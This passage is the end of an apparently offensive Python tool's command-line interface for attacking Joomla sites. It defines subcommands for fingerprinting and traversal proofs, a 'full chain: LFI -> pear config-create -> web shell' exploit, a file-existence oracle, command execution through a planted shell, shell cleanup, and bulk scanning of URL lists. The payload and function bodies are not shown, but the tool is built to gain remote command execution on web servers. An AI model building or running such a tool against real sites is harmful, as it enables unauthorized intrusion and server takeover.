    p.add_argument("--insecure", "-k", action="store_true", help="skip TLS verification")
    p.add_argument("--proxy", help="http://host:port")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--delay", type=float, default=0.0, help="base delay between requests (jittered)")
    p.add_argument("--retries", type=int, default=2)
    p.add_argument("--threads", type=int, default=6)
    p.add_argument("--verbose", "-v", action="store_true")
    sub = p.add_subparsers(dest="command", required=True)

    c = sub.add_parser("check", help="fingerprint, version, oracle, traversal proof")
    c.add_argument("--url", required=True)
    c.add_argument("--find-pear", action="store_true", help="also locate pearcmd.php")
    c.add_argument("--json", action="store_true", help="JSON on stdout, log lines on stderr")
    c.set_defaults(func=cmd_check)

    e = sub.add_parser("exploit", help="full chain: LFI -> pear config-create -> web shell")
    e.add_argument("--url", required=True)
    e.add_argument("--webroot", help="absolute Joomla root, e.g. /var/www/html")
    e.add_argument("--pearcmd", help="absolute pearcmd path without .php")
    e.add_argument("--shell-name", help="filename to write under the webroot")
    e.add_argument("--payload", default=DEFAULT_PAYLOAD)
    e.add_argument("--force", action="store_true", help="proceed without the traversal canary")
    e.set_defaults(func=cmd_exploit)

    x = sub.add_parser("exists", help="file existence oracle for arbitrary .php paths")
    x.add_argument("--url", required=True)
    x.add_argument("path", nargs="+", help="absolute path without the trailing .php")
    x.set_defaults(func=cmd_exists)

    r = sub.add_parser("cmd", help="run a command through an existing shell")
    r.add_argument("--url", required=True)
    r.add_argument("--shell", required=True)
    r.add_argument("--cmd", required=True)
    r.set_defaults(func=cmd_cmd)

    s = sub.add_parser("clean", help="remove a written shell and verify it is gone")
    s.add_argument("--url", required=True)
    s.add_argument("--shell", required=True)
    s.add_argument("--path", help="absolute path of the written file, if known")
    s.set_defaults(func=cmd_clean)

    s = sub.add_parser("scan", help="bulk triage from a URL list")
    s.add_argument("--file", required=True)
    s.set_defaults(func=cmd_scan)

    args = p.parse_args(argv)
    if not should_color():
        disable_color()
    try:
        return args.func(args)
    except KeyboardInterrupt:
        log("interrupted", "warn")
        return 130


if __name__ == "__main__":
    sys.exit(main())
